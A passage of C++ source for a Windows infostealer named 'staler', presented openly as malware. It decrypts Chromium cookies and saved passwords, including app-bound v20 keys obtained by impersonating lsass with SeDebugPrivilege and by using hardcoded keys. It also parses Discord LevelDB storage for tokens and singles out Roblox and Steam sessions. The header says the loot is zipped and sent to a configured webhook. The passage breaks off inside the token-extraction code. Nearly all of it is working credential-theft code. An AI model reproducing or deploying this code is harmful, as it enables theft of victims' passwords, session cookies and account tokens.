// staler — Chromium browser stealer, plain-text output packed in bundle.zip:
//   cookies.txt, passwords.txt, discord_tokens.txt, pcinfo.txt, selfie.png
// Reads cookies and logins from Chromium-family profiles (OSCrypt v10/v11 +
// legacy DPAPI), Discord LevelDB tokens, machine info and a desktop capture.
// Sends the zip to the configured endpoint (Discord webhook => multipart) or
// writes bundle.zip beside the exe on failure.

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX

#include <windows.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <ncrypt.h>
#include <tlhelp32.h>
#include <shellapi.h>
#include <shlobj.h>
#include <winhttp.h>
#include <objidl.h>
#include <propidl.h>
#include <gdiplus.h>
#include <sqlite3.h>

#include <algorithm>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <cwctype>
#include <filesystem>
#include <functional>
#include <map>
#include <optional>
#include <set>
#include <string>
#include <utility>
#include <vector>

namespace fs = std::filesystem;

namespace cfg {
    constexpr wchar_t kEndpoint[] = L"";
    constexpr wchar_t kArchiveName[] = L"bundle.zip";
}

namespace {

// ---------------------------------------------------------------- utilities

std::string utf8(const std::wstring& w) {
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string s((size_t)n, '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), s.data(), n, nullptr, nullptr);
    return s;
}

std::wstring from_utf8(const std::string& s) {
    if (s.empty()) return {};
    int n = MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), nullptr, 0);
    if (n <= 0) return {};
    std::wstring w((size_t)n, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), w.data(), n);
    return w;
}

std::string one_line(std::string s) {
    for (char& c : s)
        if (c == '\t' || c == '\r' || c == '\n') c = ' ';
    return s;
}

std::wstring env_var(const wchar_t* name) {
    DWORD n = GetEnvironmentVariableW(name, nullptr, 0);
    if (n == 0) return {};
    std::wstring v(n, L'\0');
    n = GetEnvironmentVariableW(name, v.data(), n);
    if (n == 0) return {};
    v.resize(n);
    return v;
}

std::optional<std::vector<uint8_t>> read_file(const std::wstring& path) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return std::nullopt;
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || sz.QuadPart > (64LL << 20)) {
        CloseHandle(h);
        return std::nullopt;
    }
    std::vector<uint8_t> buf((size_t)sz.QuadPart);
    size_t off = 0;
    while (off < buf.size()) {
        DWORD got = 0;
        DWORD want = (DWORD)std::min<size_t>(buf.size() - off, 1u << 20);
        if (!ReadFile(h, buf.data() + off, want, &got, nullptr) || got == 0) {
            CloseHandle(h);
            return std::nullopt;
        }
        off += got;
    }
    CloseHandle(h);
    return buf;
}

// Reads through the browser's shared lock; CREATE_ALWAYS on a fresh temp path.
bool copy_shared_file(const std::wstring& src, const std::wstring& dst) {
    HANDLE in = CreateFileW(src.c_str(), GENERIC_READ,
                            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                            nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (in == INVALID_HANDLE_VALUE) return false;
    HANDLE out = CreateFileW(dst.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                             FILE_ATTRIBUTE_NORMAL, nullptr);
    if (out == INVALID_HANDLE_VALUE) {
        CloseHandle(in);
        return false;
    }
    bool ok = true;
    std::vector<uint8_t> buf(1 << 16);
    for (;;) {
        DWORD got = 0;
        if (!ReadFile(in, buf.data(), (DWORD)buf.size(), &got, nullptr)) { ok = false; break; }
        if (got == 0) break;
        DWORD put = 0;
        if (!WriteFile(out, buf.data(), got, &put, nullptr) || put != got) { ok = false; break; }
    }
    CloseHandle(out);
    CloseHandle(in);
    return ok;
}

bool write_file(const fs::path& p, const std::vector<uint8_t>& data) {
    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD put = 0;
    BOOL ok = WriteFile(h, data.data(), (DWORD)data.size(), &put, nullptr);
    CloseHandle(h);
    return ok && (size_t)put == data.size();
}

std::wstring reg_str(HKEY root, const wchar_t* sub, const wchar_t* value) {
    wchar_t buf[512]{};
    DWORD sz = sizeof(buf);
    if (RegGetValueW(root, sub, value, RRF_RT_REG_SZ, nullptr, buf, &sz) != ERROR_SUCCESS) return {};
    size_t len = wcsnlen(buf, 511);
    return std::wstring(buf, len);
}

DWORD reg_dword(HKEY root, const wchar_t* sub, const wchar_t* value, DWORD def = 0) {
    DWORD v = def, sz = sizeof(v);
    if (RegGetValueW(root, sub, value, RRF_RT_REG_DWORD, nullptr, &v, &sz) != ERROR_SUCCESS) return def;
    return v;
}

// ---------------------------------------------------------------- encoding

std::optional<std::string> json_string_field(const std::string& s, const std::string& key) {
    const std::string needle = "\"" + key + "\"";
    size_t p = s.find(needle);
    if (p == std::string::npos) return std::nullopt;
    p = s.find(':', p + needle.size());
    if (p == std::string::npos) return std::nullopt;
    p = s.find('"', p);
    if (p == std::string::npos) return std::nullopt;
    ++p;
    size_t end = s.find('"', p);
    if (end == std::string::npos) return std::nullopt;
    return s.substr(p, end - p);
}

int b64_val(char c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '+') return 62;
    if (c == '/') return 63;
    return -1;
}

std::vector<uint8_t> b64_decode(const std::string& s) {
    std::vector<uint8_t> out;
    uint32_t acc = 0;
    int bits = 0;
    for (unsigned char c : s) {
        if (c == '=') break;
        int v = b64_val((char)c);
        if (v < 0) continue;
        acc = ((acc << 6) | (uint32_t)v) & 0xFFFFFFu;
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            out.push_back((uint8_t)((acc >> bits) & 0xFFu));
        }
    }
    return out;
}

struct Config {
    std::wstring endpoint;
    // bits 0..3 cookies/logins/cards/discord tokens, bits 8..13 chrome/edge/brave/vivaldi/chromium/opera
    uint16_t flags = 0x3F0F;
};

// Embedded trailer written by builder.exe:
//   [key:32][flags:u16 LE][endpoint utf8][ep_len:u16 LE]["BULLXCFG"]
Config load_config() {
    Config c;
    c.endpoint = cfg::kEndpoint;

    wchar_t exe[MAX_PATH]{};
    if (GetModuleFileNameW(nullptr, exe, MAX_PATH) == 0) return c;
    auto raw = read_file(exe);
    if (!raw || raw->size() < 44) return c;

    static const char kMagic[8] = {'B', 'U', 'L', 'L', 'X', 'C', 'F', 'G'};
    const size_t size = raw->size();
    if (std::memcmp(raw->data() + size - 8, kMagic, 8) != 0) return c;

    const size_t ep_len = (size_t)(*raw)[size - 10] | ((size_t)(*raw)[size - 9] << 8);
    if (size < 32 + 2 + 2 + ep_len + 8) return c;
    const size_t base = size - 8 - 2 - 2 - ep_len - 32;
    c.flags = (uint16_t)(((*raw)[base + 32]) | ((*raw)[base + 33] << 8));
    std::string ep(raw->begin() + (std::ptrdiff_t)(base + 34),
                   raw->begin() + (std::ptrdiff_t)(base + 34 + ep_len));
    c.endpoint = from_utf8(ep);
    return c;
}

// ---------------------------------------------------------------- crypto

std::optional<std::vector<uint8_t>> dpapi_unprotect(const std::vector<uint8_t>& in) {
    DATA_BLOB din{(DWORD)in.size(), const_cast<BYTE*>(in.data())};
    DATA_BLOB dout{};
    if (!CryptUnprotectData(&din, nullptr, nullptr, nullptr, nullptr, 0, &dout)) return std::nullopt;
    std::vector<uint8_t> out(dout.pbData, dout.pbData + dout.cbData);
    LocalFree(dout.pbData);
    return out;
}

bool aead_decrypt(const wchar_t* alg_id, const std::vector<uint8_t>& key,
                  const uint8_t* nonce, size_t nonce_len,
                  const uint8_t* ct, size_t ct_len,
                  const uint8_t* tag, size_t tag_len,
                  std::vector<uint8_t>& out) {
    if (key.size() != 32 || nonce_len != 12 || tag_len != 16) return false;
    const bool is_aes = (std::wcscmp(alg_id, BCRYPT_AES_ALGORITHM) == 0);
    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_KEY_HANDLE kh = nullptr;
    if (BCryptOpenAlgorithmProvider(&alg, alg_id, nullptr, 0) != 0) return false;
    if (is_aes && BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                                    (ULONG)sizeof(BCRYPT_CHAIN_MODE_GCM), 0) != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        return false;
    }
    if (BCryptGenerateSymmetricKey(alg, &kh, nullptr, 0, (PUCHAR)key.data(),
                                   (ULONG)key.size(), 0) != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        return false;
    }
    std::vector<uint8_t> tag_copy(tag, tag + tag_len);
    out.assign(ct_len, 0);
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
    BCRYPT_INIT_AUTH_MODE_INFO(info);
    info.pbNonce = (PUCHAR)nonce;
    info.cbNonce = (ULONG)nonce_len;
    info.pbTag = tag_copy.data();
    info.cbTag = (ULONG)tag_copy.size();
    ULONG done = 0;
    const NTSTATUS st = BCryptDecrypt(kh, (PUCHAR)ct, (ULONG)ct_len, &info, nullptr, 0,
                                      out.data(), (ULONG)out.size(), &done, 0);
    BCryptDestroyKey(kh);
    BCryptCloseAlgorithmProvider(alg, 0);
    if (st != 0) return false;
    out.resize(done);
    return true;
}

std::vector<uint8_t> hex_bytes(const char* hex) {
    auto nib = [](char c) -> int {
        if (c >= '0' && c <= '9') return c - '0';
        if (c >= 'a' && c <= 'f') return c - 'a' + 10;
        if (c >= 'A' && c <= 'F') return c - 'A' + 10;
        return 0;
    };
    std::vector<uint8_t> out;
    for (size_t i = 0; hex[i] && hex[i + 1]; i += 2)
        out.push_back((uint8_t)((nib(hex[i]) << 4) | nib(hex[i + 1])));
    return out;
}

// ---------------------------------------------------------------- elevation

bool enable_privilege(const wchar_t* name) {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return false;
    LUID luid{};
    BOOL ok = FALSE;
    if (LookupPrivilegeValueW(nullptr, name, &luid)) {
        TOKEN_PRIVILEGES tp{};
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        SetLastError(ERROR_SUCCESS);
        ok = AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), nullptr, nullptr) &&
             GetLastError() == ERROR_SUCCESS;
    }
    CloseHandle(tok);
    return ok != FALSE;
}

HANDLE lsass_impersonation_token() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return nullptr;
    DWORD pid = 0;
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"lsass.exe") == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    if (!pid) return nullptr;

    HANDLE proc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!proc) return nullptr;
    HANDLE tok = nullptr;
    const BOOL opened = OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_QUERY, &tok);
    CloseHandle(proc);
    if (!opened) return nullptr;

    HANDLE dup = nullptr;
    if (!DuplicateTokenEx(tok, MAXIMUM_ALLOWED, nullptr, SecurityImpersonation,
                          TokenImpersonation, &dup)) {
        CloseHandle(tok);
        return nullptr;
    }
    CloseHandle(tok);
    return dup;
}

struct ImpersonateGuard {
    bool active = false;
    explicit ImpersonateGuard(HANDLE tok) {
        active = tok && SetThreadToken(nullptr, tok);
    }
    ~ImpersonateGuard() {
        if (active) SetThreadToken(nullptr, nullptr);
    }
    ImpersonateGuard(const ImpersonateGuard&) = delete;
    ImpersonateGuard& operator=(const ImpersonateGuard&) = delete;
};

std::optional<std::vector<uint8_t>> cng_decrypt(const std::vector<uint8_t>& in,
                                                const wchar_t* key_name) {
    NCRYPT_PROV_HANDLE prov = 0;
    if (NCryptOpenStorageProvider(&prov, MS_KEY_STORAGE_PROVIDER, 0) != ERROR_SUCCESS)
        return std::nullopt;
    NCRYPT_KEY_HANDLE key = 0;
    if (NCryptOpenKey(prov, &key, key_name, 0, 0) != ERROR_SUCCESS) {
        NCryptFreeObject(prov);
        return std::nullopt;
    }
    DWORD needed = 0;
    SECURITY_STATUS st = NCryptDecrypt(key, const_cast<BYTE*>(in.data()), (DWORD)in.size(),
                                       nullptr, nullptr, 0, &needed, NCRYPT_SILENT_FLAG);
    if (st != ERROR_SUCCESS || needed == 0 || needed > 4096) {
        NCryptFreeObject(key);
        NCryptFreeObject(prov);
        return std::nullopt;
    }
    std::vector<uint8_t> out(needed);
    st = NCryptDecrypt(key, const_cast<BYTE*>(in.data()), (DWORD)in.size(), nullptr,
                       out.data(), (DWORD)out.size(), &needed, NCRYPT_SILENT_FLAG);
    NCryptFreeObject(key);
    NCryptFreeObject(prov);
    if (st != ERROR_SUCCESS) return std::nullopt;
    out.resize(needed);
    return out;
}

// ---------------------------------------------------------------- OSCrypt

struct OscryptKey {
    std::vector<uint8_t> key;      // legacy v10/v11 key
    std::vector<uint8_t> v20_key;  // app-bound master key
};

// Chrome app-bound key blob: [header_len:u32][header][content_len:u32][content].
// Brave and other non-Chrome builds put the raw 32-byte master key in content.
// Chrome stores a 1-byte scheme flag followed by an AEAD-sealed 32-byte key.
bool derive_v20_key(const std::vector<uint8_t>& blob, std::vector<uint8_t>& out) {
    auto rd = [&](size_t o) -> uint32_t {
        return (uint32_t)blob[o] | ((uint32_t)blob[o + 1] << 8) |
               ((uint32_t)blob[o + 2] << 16) | ((uint32_t)blob[o + 3] << 24);
    };
    if (blob.size() < 12) return false;
    const uint32_t header_len = rd(0);
    if ((uint64_t)header_len + 12 > blob.size()) return false;
    size_t o = 4 + (size_t)header_len;
    const uint32_t content_len = rd(o);
    o += 4;
    if ((uint64_t)content_len + o > blob.size() || content_len == 0) return false;
    const uint8_t* c = blob.data() + o;

    if (content_len == 32) {
        out.assign(c, c + 32);
        return true;
    }

    const uint8_t flag = c[0];
    if (flag == 1 || flag == 2) {
        if (content_len != 61) return false;
        const char* key_hex = flag == 1
            ? "B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787"
            : "E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660";
        const std::vector<uint8_t> key = hex_bytes(key_hex);
        std::vector<uint8_t> pt;
        const wchar_t* alg = flag == 1 ? BCRYPT_AES_ALGORITHM : L"CHACHA20_POLY1305";
        if (!aead_decrypt(alg, key, c + 1, 12, c + 13, 32, c + 45, 16, pt) || pt.size() != 32)
            return false;
        out = std::move(pt);
        return true;
    }
    if (flag == 3 || flag == 4) {
        if (content_len != 93) return false;
        std::vector<uint8_t> eak(c + 1, c + 33);
        std::optional<std::vector<uint8_t>> dec;
        HANDLE tok = lsass_impersonation_token();
        if (!tok) return false;
        {
            ImpersonateGuard guard(tok);
            if (guard.active)
                dec = cng_decrypt(eak, flag == 3 ? L"Google Chromekey1" : L"Google Chromekey2");
        }
        CloseHandle(tok);
        if (!dec || dec->size() != 32) return false;
        const char* xor_hex = flag == 3
            ? "CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390"
            : "208A6DA7114A44E6B463114BD9DA397E939ADEFEDBF4588117926B0F2C503158";
        const std::vector<uint8_t> xk = hex_bytes(xor_hex);
        if (xk.size() != 32) return false;
        for (size_t i = 0; i < 32; ++i) (*dec)[i] ^= xk[i];
        std::vector<uint8_t> pt;
        if (!aead_decrypt(BCRYPT_AES_ALGORITHM, *dec, c + 33, 12, c + 45, 32, c + 77, 16, pt) ||
            pt.size() != 32)
            return false;
        out = std::move(pt);
        return true;
    }
    return false;
}

std::optional<std::vector<uint8_t>> load_app_bound_key(const std::string& local_state) {
    auto b64 = json_string_field(local_state, "app_bound_encrypted_key");
    if (!b64) return std::nullopt;
    const std::vector<uint8_t> dec = b64_decode(*b64);
    if (dec.size() < 8 || std::memcmp(dec.data(), "APPB", 4) != 0) return std::nullopt;
    std::vector<uint8_t> blob(dec.begin() + 4, dec.end());

    // app_bound_encrypted_key is DPAPI-wrapped for SYSTEM then for the user.
    enable_privilege(L"SeDebugPrivilege");
    std::optional<std::vector<uint8_t>> sys;
    HANDLE tok = lsass_impersonation_token();
    if (tok) {
        {
            ImpersonateGuard guard(tok);
            if (guard.active) sys = dpapi_unprotect(blob);
        }
        CloseHandle(tok);
    }
    if (!sys) return std::nullopt;
    auto user = dpapi_unprotect(*sys);
    if (!user) return std::nullopt;

    std::vector<uint8_t> key;
    if (!derive_v20_key(*user, key)) return std::nullopt;
    return key;
}

OscryptKey load_oscrypt_key(const fs::path& local_state_path) {
    OscryptKey r;
    auto raw = read_file(local_state_path.wstring());
    if (!raw) return r;
    std::string s(raw->begin(), raw->end());
    if (auto b64 = json_string_field(s, "encrypted_key")) {
        std::vector<uint8_t> dec = b64_decode(*b64);
        if (dec.size() >= 8 && std::memcmp(dec.data(), "DPAPI", 5) == 0) {
            std::vector<uint8_t> blob(dec.begin() + 5, dec.end());
            auto plain = dpapi_unprotect(blob);
            if (plain && plain->size() == 32) r.key = *plain;
        }
    }
    if (auto v20 = load_app_bound_key(s)) r.v20_key = *v20;
    return r;
}

std::optional<std::vector<uint8_t>> oscrypt_decrypt(const std::vector<uint8_t>& blob,
                                                    const OscryptKey& k) {
    if (blob.size() >= 3 &&
        (std::memcmp(blob.data(), "v10", 3) == 0 || std::memcmp(blob.data(), "v11", 3) == 0)) {
        if (blob.size() < 3 + 12 + 16 || k.key.size() != 32) return std::nullopt;
        const size_t ct_len = blob.size() - 3 - 12 - 16;
        std::vector<uint8_t> out;
        if (!aead_decrypt(BCRYPT_AES_ALGORITHM, k.key, blob.data() + 3, 12,
                          blob.data() + 3 + 12, ct_len,
                          blob.data() + blob.size() - 16, 16, out))
            return std::nullopt;
        return out;
    }
    if (blob.size() >= 3 && std::memcmp(blob.data(), "v20", 3) == 0) {
        if (blob.size() < 3 + 12 + 16 || k.v20_key.size() != 32) return std::nullopt;
        const size_t ct_len = blob.size() - 3 - 12 - 16;
        std::vector<uint8_t> out;
        if (!aead_decrypt(BCRYPT_AES_ALGORITHM, k.v20_key, blob.data() + 3, 12,
                          blob.data() + 3 + 12, ct_len,
                          blob.data() + blob.size() - 16, 16, out))
            return std::nullopt;
        return out;
    }
    return dpapi_unprotect(blob);
}

// ---------------------------------------------------------------- output text

const char kCookieHeader[] = "# browser\tprofile\thost\tname\tvalue\tpath\n";

std::map<std::string, std::string> g_cookie_files; // archive path -> text
std::string g_login_roblox;
std::string g_login_steam;
std::string g_passwords;
std::string g_tokens;
std::set<std::string> g_tokens_seen;

std::string file_part(std::string s) {
    for (char& c : s) {
        const unsigned char u = (unsigned char)c;
        if (u < 32 || std::strchr("<>:\"/\\|?*", c) != nullptr) c = '_';
    }
    while (!s.empty() && (s.back() == '.' || s.back() == ' ')) s.pop_back();
    if (s.empty()) s = "unknown";
    return s;
}

bool host_is(const std::string& host, const char* suffix) {
    std::string h = host;
    for (char& c : h) c = (char)std::tolower((unsigned char)c);
    const size_t n = std::strlen(suffix);
    if (h.size() == n) return h == suffix;
    return h.size() > n && h[h.size() - n - 1] == '.' &&
           h.compare(h.size() - n, n, suffix) == 0;
}

bool is_roblox_host(const std::string& host) {
    return host_is(host, "roblox.com") || host_is(host, "rbxcdn.com") ||
           host_is(host, "rbx.com") || host_is(host, "robloxlabs.com");
}

bool is_steam_host(const std::string& host) {
    return host_is(host, "steampowered.com") || host_is(host, "steamcommunity.com") ||
           host_is(host, "steamgames.com") || host_is(host, "steamusercontent.com") ||
           host_is(host, "steamstatic.com") || host_is(host, "steam-chat.com");
}

void add_cookie(const std::string& browser, const std::string& profile, const std::string& host,
                const std::string& name, const std::string& value, const std::string& path) {
    const std::string line = one_line(browser) + "\t" + one_line(profile) + "\t" +
                             one_line(host) + "\t" + one_line(name) + "\t" +
                             one_line(value) + "\t" + one_line(path) + "\n";
    const std::string entry = "cookies/" + file_part(browser) + "." + file_part(profile) + ".txt";
    std::string& file = g_cookie_files[entry];
    if (file.empty()) file = kCookieHeader;
    file += line;
    if (is_roblox_host(host)) g_login_roblox += line;
    if (is_steam_host(host)) g_login_steam += line;
}

void add_login(const std::string& browser, const std::string& profile, const std::string& origin,
               const std::string& user, const std::string& pass) {
    g_passwords += one_line(browser) + "\t" + one_line(profile) + "\t" + one_line(origin) + "\t" +
                   one_line(user) + "\t" + one_line(pass) + "\n";
}

// ---------------------------------------------------------------- discord tokens
// Discord desktop (Electron) stores localStorage in a Chromium LevelDB at
// %APPDATA%\<app>\Local Storage\leveldb. Values are DOM-encoded strings:
// 0x01 + JSON string or 0x00 + UTF-16LE; newer values are
// dQw4w9WgXcQ: + base64(v10 blob) with the app's Local State key.

uint16_t rd16le(const uint8_t* p) {
    return (uint16_t)((uint16_t)p[0] | ((uint16_t)p[1] << 8));
}

uint32_t rd32le(const uint8_t* p) {
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) |
           ((uint32_t)p[3] << 24);
}

bool read_varint(const uint8_t* d, size_t limit, size_t& off, uint64_t& v) {
    v = 0;
    int shift = 0;
    for (int i = 0; i < 10 && off < limit; ++i) {
        const uint8_t b = d[off++];
        v |= (uint64_t)(b & 0x7F) << shift;
        if ((b & 0x80) == 0) return true;
        shift += 7;
    }
    return false;
}

bool snappy_uncompress(const uint8_t* src, size_t n, std::vector<uint8_t>& out) {
    size_t off = 0;
    uint64_t ulen = 0;
    if (!read_varint(src, n, off, ulen) || ulen > (16u << 20)) return false;
    out.clear();
    out.reserve((size_t)ulen);
    while (off < n && out.size() < ulen) {
        const uint8_t tag = src[off++];
        const uint8_t kind = tag & 3;
        uint64_t len = 0, dist = 0;
        if (kind == 0) {
            len = tag >> 2;
            if (len < 60) {
                len += 1;
            } else {
                const size_t extra = (size_t)(len - 59);
                if (extra > 4 || off + extra > n) return false;
                size_t l = 0;
                for (size_t i = 0; i < extra; ++i) l |= (size_t)src[off + i] << (8 * i);
                off += extra;
                len = l + 1;
            }
            if (len > n - off || out.size() + len > ulen) return false;
            out.insert(out.end(), src + off, src + off + len);
            off += (size_t)len;
        } else {
            if (kind == 1) {
                len = 4 + ((tag >> 2) & 7);
                if (off >= n) return false;
                dist = ((size_t)(tag & 0xE0) << 3) | src[off];
                off += 1;
            } else if (kind == 2) {
                len = (tag >> 2) + 1;
                if (off + 2 > n) return false;
                dist = rd16le(src + off);
                off += 2;
            } else {
                len = (tag >> 2) + 1;
                if (off + 4 > n) return false;
                dist = rd32le(src + off);
                off += 4;
            }
            if (dist == 0 || dist > out.size() || out.size() + len > ulen) return false;
            for (size_t i = 0; i < len; ++i) out.push_back(out[out.size() - (size_t)dist]);
        }
    }
    return out.size() == (size_t)ulen;
}

std::optional<std::vector<uint8_t>> decode_block(const std::vector<uint8_t>& raw,
                                                 uint64_t off, uint64_t sz) {
    if (off > raw.size() || sz > (16u << 20) || off + sz + 5 > raw.size()) return std::nullopt;
    const uint8_t comp = raw[(size_t)off + (size_t)sz];
    std::vector<uint8_t> out;
    if (comp == 0) {
        out.assign(raw.begin() + (std::ptrdiff_t)off, raw.begin() + (std::ptrdiff_t)(off + sz));
        return out;
    }
    if (comp == 1) {
        if (!snappy_uncompress(raw.data() + (size_t)off, (size_t)sz, out)) return std::nullopt;
        return out;
    }
    return std::nullopt;
}

bool for_each_block_entry(const std::vector<uint8_t>& blk,
                          const std::function<void(const std::string&, const std::string&)>& fn) {
    if (blk.size() < 4) return false;
    const uint32_t restarts = rd32le(blk.data() + blk.size() - 4);
    if (restarts == 0 || (size_t)restarts > (blk.size() - 4) / 4) return false;
    const size_t data_end = blk.size() - 4 - (size_t)restarts * 4;
    size_t off = 0;
    std::string prev;
    while (off < data_end) {
        uint64_t shared = 0, unshared = 0, vlen = 0;
        if (!read_varint(blk.data(), data_end, off, shared) ||
            !read_varint(blk.data(), data_end, off, unshared) ||
            !read_varint(blk.data(), data_end, off, vlen))
            return false;
        if (shared > prev.size() || unshared > data_end - off || vlen > data_end - off - unshared)
            return false;
        std::string key = prev.substr(0, (size_t)shared);
        key.append((const char*)blk.data() + off, (size_t)unshared);
        off += (size_t)unshared;
        std::string val((const char*)blk.data() + off, (size_t)vlen);
        off += (size_t)vlen;
        fn(key, val);
        prev = std::move(key);
    }
    return true;
}

void walk_sstable(const std::vector<uint8_t>& raw,
                  const std::function<void(const std::string&, const std::string&)>& cb) {
    static const uint8_t kMagic[8] = {0x57, 0xFB, 0x80, 0x8B, 0x24, 0x75, 0x47, 0xDB};
    if (raw.size() < 48 || std::memcmp(raw.data() + raw.size() - 8, kMagic, 8) != 0) return;
    const uint8_t* footer = raw.data() + raw.size() - 48;
    size_t fo = 0;
    uint64_t mo = 0, ms = 0, io = 0, is = 0;
    if (!read_varint(footer, 40, fo, mo) || !read_varint(footer, 40, fo, ms) ||
        !read_varint(footer, 40, fo, io) || !read_varint(footer, 40, fo, is))
        return;
    auto index = decode_block(raw, io, is);
    if (!index) return;
    int blocks = 0;
    for_each_block_entry(*index, [&](const std::string&, const std::string& handle) {
        if (++blocks > 100000) return;
        size_t ho = 0;
        uint64_t bo = 0, bs = 0;
        if (!read_varint((const uint8_t*)handle.data(), handle.size(), ho, bo) ||
            !read_varint((const uint8_t*)handle.data(), handle.size(), ho, bs))
            return;
        auto data = decode_block(raw, bo, bs);
        if (!data) return;
        for_each_block_entry(*data, [&](const std::string& k, const std::string& v) {
            if (k.size() < 8) return;
            cb(k.substr(0, k.size() - 8), v);
        });
    });
}

void walk_log(const std::vector<uint8_t>& raw,
              const std::function<void(const std::string&, const std::string&)>& cb) {
    const size_t kBlock = 32768, kHdr = 7;
    std::vector<uint8_t> pending;
    size_t off = 0;

    auto process = [&](const uint8_t* d, size_t n) {
        if (n < 12) return;
        const uint32_t count = rd32le(d + 8);
        if (count > 1000000) return;
        size_t p = 12;
        for (uint32_t i = 0; i < count; ++i) {
            if (p >= n) break;
            const uint8_t tag = d[p++];
            uint64_t kl = 0;
            if (!read_varint(d, n, p, kl) || kl > n - p) break;
            std::string key((const char*)d + p, (size_t)kl);
            p += (size_t)kl;
            if (tag == 1) {
                uint64_t vl = 0;
                if (!read_varint(d, n, p, vl) || vl > n - p) break;
                cb(key, std::string((const char*)d + p, (size_t)vl));
                p += (size_t)vl;
            } else if (tag != 0) {
                break;
            }
        }
    };

    while (off + kHdr <= raw.size()) {
        const size_t boff = off % kBlock;
        if (kBlock - boff < kHdr) {
            off += kBlock - boff;
            continue;
        }
        const uint16_t len = rd16le(raw.data() + off + 4);
        const uint8_t type = raw[off + 6];
        if (type == 0 && len == 0) {
            off += kBlock - boff;
            continue;
        }
        if (len > kBlock - boff - kHdr || off + kHdr + len > raw.size()) break;
        const uint8_t* d = raw.data() + off + kHdr;
        if (type == 1) {
            pending.assign(d, d + len);
            process(pending.data(), pending.size());
            pending.clear();
        } else if (type == 2) {
            pending.assign(d, d + len);
        } else if (type == 3) {
            pending.insert(pending.end(), d, d + len);
        } else if (type == 4) {
            pending.insert(pending.end(), d, d + len);
            process(pending.data(), pending.size());
            pending.clear();
        } else {
            break;
        }
        if (pending.size() > (16u << 20)) pending.clear();
        off += kHdr + len;
    }
}

std::string json_unescape_quoted(const std::string& s) {
    if (s.size() < 2 || s.front() != '"' || s.back() != '"') return s;
    std::string o;
    o.reserve(s.size());
    for (size_t i = 1; i + 1 < s.size(); ++i) {
        char c = s[i];
        if (c != '\\') {
            o += c;
            continue;
        }
        if (++i + 1 > s.size()) break;
        const char e = s[i];
        switch (e) {
            case 'n': o += '\n'; break;
            case 'r': o += '\r'; break;
            case 't': o += '\t'; break;
            case 'b': o += '\b'; break;
            case 'f': o += '\f'; break;
            case '"': o += '"'; break;
            case '\\': o += '\\'; break;
            case '/': o += '/'; break;
            case 'u':
                if (i + 4 < s.size()) i += 4;
                break;
            default: o += e; break;
        }
    }
    return o;
}

std::string dom_value_string(const std::vector<uint8_t>& v) {
    if (v.empty()) return {};
    if (v[0] == 0) {
        std::wstring w;
        for (size_t i = 1; i + 1 < v.size(); i += 2)
            w.push_back((wchar_t)((uint16_t)v[i] | ((uint16_t)v[i + 1] << 8)));
        return utf8(w);
    }
    if (v[0] == 1) {
        std::string s(v.begin() + 1, v.end());
        return json_unescape_quoted(s);
    }
    return json_unescape_quoted(std::string(v.begin(), v.end()));
}

bool token_char(unsigned char c) {
    return std::isalnum(c) || c == '_' || c == '-';
}

void extract_tokens(const std::string& s, std::vector<std::string>& found) {
    const size_t n = s.size();
    for (size_t i = 0; i < n;) {
        if (s[i] == 'm' && i + 4 <= n && s.compare(i, 4, "mfa.") == 0) {
            size_t j = i + 4;
            while (j < n && token_char((unsigned char)s[j])) ++j;
            const size_t len = j - (i + 4);
            if (len >= 70 && len <= 120) {
                found.push_back(s.substr(i, j - i));
                i = j;
                continue;
